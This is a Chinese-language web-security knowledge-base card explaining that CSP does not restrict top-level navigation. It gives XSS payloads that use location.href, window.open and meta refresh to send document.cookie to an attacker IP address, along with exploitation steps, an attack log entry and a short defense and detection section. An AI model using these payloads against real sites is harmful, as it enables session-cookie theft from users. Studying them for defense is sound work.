---
id: web-generic-xss-csp-navigation-location-meta-refresh-exfil
title: CSP 只限制资源加载不限制顶层导航：内联脚本可执行但外带通道被挡时用 location.href/window.open 拼数据跳转外带，无脚本时 meta refresh 直接导航
type: scenario
domain: web
path: web/generic/xss
technique: csp-navigation-channel-exfil
tags:
- xss
- csp
- csp-bypass
- exfiltration
- navigation
- location
- meta-refresh
- cookie
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1208
  verified_at: '2026-12-14T03:06:13+08:00'
  notes: 已对照原文全文与全部 14 张图片核对：demo 页 CSP、location.href 外带 payload 与攻击日志（GET /cookie/cl4y%3D18ddfc5a... Referer 为注入页）、meta refresh payload 与日志（GET /jump/）均与原文及截图一致；利用条件 script-src unsafe-inline、CSP 不限制顶层导航的表述准确，meta refresh 变体不携带数据已在卡内注明。原文未给版本，未填 affected_versions。dedup 候选均为 related（meta refresh 开放重定向卡为跳转钓鱼载体且自述不能窃取数据，本卡为 CSP 导航外带通道，非同链），保留成立。无 source 字段、无比赛名。
url: /docs/web/generic/xss/web-generic-xss-csp-navigation-location-meta-refresh-exfil/
draft: false
kb_aliases:
- CSP 绕过 location 跳转
- CSP 不限制跳转
- location.href 外带 cookie
- window.open 外带
- meta refresh 绕过 CSP
- 导航通道外带
---

## 一句话结论

CSP 的 `script-src`/`img-src`/`connect-src` 等 fetch 指令只约束资源加载，不约束顶层导航（`navigate-to` 从未在主流浏览器落地）；当注入点能执行内联脚本但 img/connect 等外带通道被 CSP 挡住时，用 `location.href`/`window.location`/`window.open` 把数据拼进 URL 导航到攻击者域即可外带；若完全无脚本执行，仅有 HTML 注入时也可用 `<meta http-equiv="refresh">` 让页面导航到攻击者地址（该变体本身不携带页面数据）。

## 原理

- **CSP 不限制导航**：CSP 3 的 `navigate-to` 指令未被 Chrome/Firefox 等主流浏览器实现，默认策略下 `location.href`、`window.open`、`<meta http-equiv="refresh">` 触发的顶层导航都不受 CSP 约束（`form-action` 只限制表单提交目标，`sandbox` 指令不含 `allow-top-navigation` 时才限制顶层导航）。
- **外带通道被挡时的替代路径**：若 CSP 为 `default-src 'self'`（或 img-src/connect-src 严格），XSS 常见的 `new Image()` 信标、fetch/XHR 外带都会被拦截；但页面自身导航到外部 URL 仍被允许，把 cookie/敏感数据拼进目标 URL 的 path 或 query 即可完成外带。
- **前提是脚本能执行**：该变体要求 `script-src 'unsafe-inline'`（或等效的脚本执行能力），否则内联 `<script>` 不会执行；原文将其列为利用条件之一。
- **无脚本变体**：若只有 HTML 注入、`script-src 'self'` 禁止内联脚本，仍可注入 `<meta http-equiv="refresh" content="1;url=http://attacker/">` 触发导航——CSP 不阻止 meta refresh，但该变体只完成跳转/钓鱼，不直接携带页面数据（要带数据需配合其他通道）。
- **为什么成立**：CSP 的设计目标是限制"页面能加载/执行哪些资源"，而不是"页面能导航到哪里"；导航被视为用户级行为。因此只要攻击者能控制页面输出的 URL 且页面发生导航，数据就随请求离开，且请求头 Referer 还可能带上原页面 URL 中的信息。

## 触发条件

- 存在 HTML/JS 注入点；`location`/`window.open` 变体要求 CSP 允许内联脚本执行（`script-src 'unsafe-inline'` 或等效）。
- 常规外带通道（img-src、connect-src）被 CSP 限制，无法直接发起信标/XHR。
- CSP 未使用 `sandbox`（或 sandbox 含 `allow-top-navigation`），浏览器未实现 `navigate-to`。
- 攻击者可控外部地址可接收请求并记录访问日志（含 URL path/query 中的敏感数据）。

## 利用步骤

1. 确认注入点与 CSP：`script-src` 是否允许内联执行、`img-src`/`connect-src` 是否阻断外部信标、是否设置 `sandbox`。
2. 若内联脚本可执行且外带通道被封，构造 `location.href='http://attacker/'+escape(document.cookie)` 一类跳转 payload，把数据拼进 URL。
3. 若无法执行脚本，退化为注入 `<meta http-equiv="refresh" content="1;url=http://attacker/">` 完成导航（可用于钓鱼/跳转链）。
4. 在攻击者服务器访问日志中读取被带出的数据（原文日志中出现 `GET /cookie/cl4y%3D<md5>`）。

## PoC

内联脚本可执行、外带通道被 CSP 挡住时的导航外带：

```html
<script>location.href='http://118.25.14.40:8200/cookie/'+escape(document.cookie);</script>
```

无脚本执行时的 meta refresh 导航：

```html
<meta http-equiv="refresh" content="1;url=http://118.25.14.40:8200/" >
```

原文实测证据：攻击者访问日志出现
`GET /cookie/cl4y%3D18ddfc5aead220f0ba2f6601e10a558`（Referer 为注入页），证明 cookie 经顶层导航带出；meta refresh 变体日志出现 `GET /jump/`。

## 变体与关联

- **变体**：`window.location`、`top.location`、`window.open('http://attacker/?c='+document.cookie)`；也可把数据拼进 path 而非 query，规避部分日志/代理规则。
- **变体**：无脚本的 `<meta http-equiv="refresh">` 导航；`<a href>` 需用户点击，`form-action` 若未限制也可用自动提交表单把数据 POST 出去（表单提交受 `form-action` 约束，与导航不同）。
- **关联**：严格 CSP 下无脚本时用悬挂标记直接外带数据见 [[web-generic-xss-csp-img-src-star-dangling-img-exfil]]；JSONP/图片信标等通道选择见 [[web-generic-xss-data-exfiltration-jsonp-image-beacon-multi-channel]]，本卡补充"导航"这一常被忽略的通道。
- **边界**：CSP 设置 `sandbox` 且不含 `allow-top-navigation`（或 `allow-popups` 限制 window.open）时导航被阻止；注入点无法构造脚本/HTML 时失效。

## 检测与防御

- **防御**：CSP 无法阻止顶层导航，根本仍是修复 XSS 注入点；对高敏感页面叠加 `sandbox`（不含 `allow-top-navigation`/`allow-popups`）限制导航与弹窗；在应用层对 `document.cookie` 设 HttpOnly 降低外带价值。
- **检测**：出站请求日志中出现带 cookie/敏感串的 URL path/query；Referer 显示来自业务页面的异常跳转；CSP 违规报告之外补充监控 `location`/meta refresh 相关前端行为与异常外联域名。
